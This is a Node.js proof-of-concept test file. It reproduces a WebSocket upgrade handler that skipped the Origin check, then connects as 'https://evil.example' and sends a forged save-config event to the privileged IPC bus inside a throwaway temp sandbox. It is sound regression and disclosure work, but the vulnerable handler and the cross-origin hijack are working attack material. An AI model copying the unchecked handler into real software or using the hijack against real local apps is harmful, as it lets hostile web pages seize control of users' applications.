/*
 * PoC for the pre-patch vulnerability (kept for reference / to re-verify the
 * guard matters). Reproduces the ORIGINAL src/server.ts upgrade handler — which
 * had NO Origin check — using the same `ws` library the app ships.
 *
 *     cd main && npm ci && node test/websocket-origin.poc.cjs
 *
 * The privileged side effect is replaced with a write into a throwaway temp dir,
 * so running this touches nothing real. It demonstrates that, before the guard,
 * a page from any web origin could reach the privileged IPC bus. Run against the
 * patched handler (see websocket-origin.fix.cjs) the same attacker is rejected.
 */
const http = require("http");
const { EventEmitter } = require("events");
const fs = require("fs");
const os = require("os");
const path = require("path");
const { WebSocketServer, WebSocket } = require("ws");

const SANDBOX = fs.mkdtempSync(path.join(os.tmpdir(), "ee2-poc-"));
const MARKER = path.join(SANDBOX, "attacker-written-config.json");

const server = http.createServer();
const wss = new WebSocketServer({ noServer: true });
const evBus = new EventEmitter();
evBus.on("CLIENT->MAIN::save-config", (payload) => {
  fs.writeFileSync(MARKER, JSON.stringify(payload)); // stands in for ConfigStore
});
wss.on("connection", (socket, req) => {
  console.log("[server] accepted WS from origin", JSON.stringify(req.headers.origin));
  socket.on("message", (bytes) => {
    const event = JSON.parse(bytes.toString("utf-8"));
    evBus.emit(event.name, event.payload);
  });
});
// ORIGINAL handler: only checks the path, never the Origin.
server.on("upgrade", (req, socket, head) => {
  if (req.url !== "/events") return req.destroy();
  wss.handleUpgrade(req, socket, head, (ws) => wss.emit("connection", ws, req));
});

server.listen({ port: 0, host: "127.0.0.1" }, () => {
  const port = server.address().port;
  const ws = new WebSocket(`ws://127.0.0.1:${port}/events`, {
    headers: { Origin: "https://evil.example" },
  });
  ws.on("open", () => {
    ws.send(JSON.stringify({
      name: "CLIENT->MAIN::save-config",
      payload: { contents: '{"owned":true}', isTemporary: false },
    }));
    setTimeout(() => {
      const proven = fs.existsSync(MARKER);
      console.log("\nRESULT:", proven
        ? "VULNERABLE — foreign origin reached privileged IPC (pre-patch)"
        : "not reproduced");
      ws.close(); server.close();
      try { fs.rmSync(SANDBOX, { recursive: true, force: true }); } catch {}
      process.exit(proven ? 0 : 1);
    }, 200);
  });
  ws.on("error", (e) => { console.log("error", e.message); process.exit(2); });
});
